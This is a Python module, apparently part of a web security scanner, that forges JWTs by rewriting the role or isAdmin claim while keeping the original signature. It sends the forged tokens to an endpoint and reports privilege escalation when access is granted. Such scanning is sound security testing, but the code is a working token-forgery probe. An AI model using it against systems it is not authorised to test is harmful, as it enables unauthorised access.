from core.token_utils import tamper_jwt_change_role, looks_like_jwt
from core.http_client import send_request
from core.utils import logger
from typing import Optional, Dict, Any, List
from config import settings
import json


def _try_tamper_strategies(original_token: str, try_roles: List[str]) -> List[str]:
    tampered_tokens = []
    # try role changes
    for r in try_roles:
        t = tamper_jwt_change_role(original_token, r)
        if t and looks_like_jwt(t):
            tampered_tokens.append(t)

    # try boolean isAdmin by manipulating payload directly (best-effort)
    try:
        parts = original_token.split('.')
        if len(parts) == 3:
            header_b, payload_b, sig = parts
            # base64 decode payload
            import base64
            rem = len(payload_b) % 4
            if rem == 2:
                payload_b += '=='
            elif rem == 3:
                payload_b += '='
            payload_bytes = base64.urlsafe_b64decode(payload_b.encode('utf-8'))
            payload = json.loads(payload_bytes)
            # set isAdmin true and try
            payload_copy = payload.copy()
            payload_copy['isAdmin'] = True
            new_b = json.dumps(payload_copy, separators=(",", ":")).encode('utf-8')
            new_b64 = base64.urlsafe_b64encode(new_b).decode('utf-8').rstrip('=')
            tampered_tokens.append('.'.join([header_b, new_b64, sig]))
    except Exception:
        pass

    return list(dict.fromkeys(tampered_tokens))


def check_token_tamper(endpoint: str, original_token: str, try_roles: List[str] = None) -> Optional[Dict[str, Any]]:
    """Attempt several JWT tampering strategies and test whether access is granted.

    Returns a finding dict when a tampered token grants access.
    """
    if not original_token or not isinstance(original_token, str):
        return None

    try_roles = try_roles or getattr(settings, "PRIV_TAMPER_ROLES", ["admin"]) or ["admin"]

    tampered_candidates = _try_tamper_strategies(original_token, try_roles)
    for t in tampered_candidates:
        try:
            resp = send_request("GET", endpoint, headers={"Authorization": f"Bearer {t}"})
        except Exception as e:
            logger.debug("Privilege tamper request error: %s", e)
            continue

        if resp is None:
            continue

        try:
            content_type = resp.headers.get("content-type", "")
            body = resp.json() if content_type.startswith("application/json") else resp.text[:500]
        except Exception:
            body = resp.text[:500]

        if resp.status_code in (200, 201):
            return {
                "type": "PRIV_ESCALATION",
                "endpoint": endpoint,
                "tampered_token_snippet": (t[:80] + "...") if len(t) > 80 else t,
                "status": resp.status_code,
                "body": body,
                "note": "Tampered token granted access — server may not verify token signature or uses weak verification."
            }

    return None
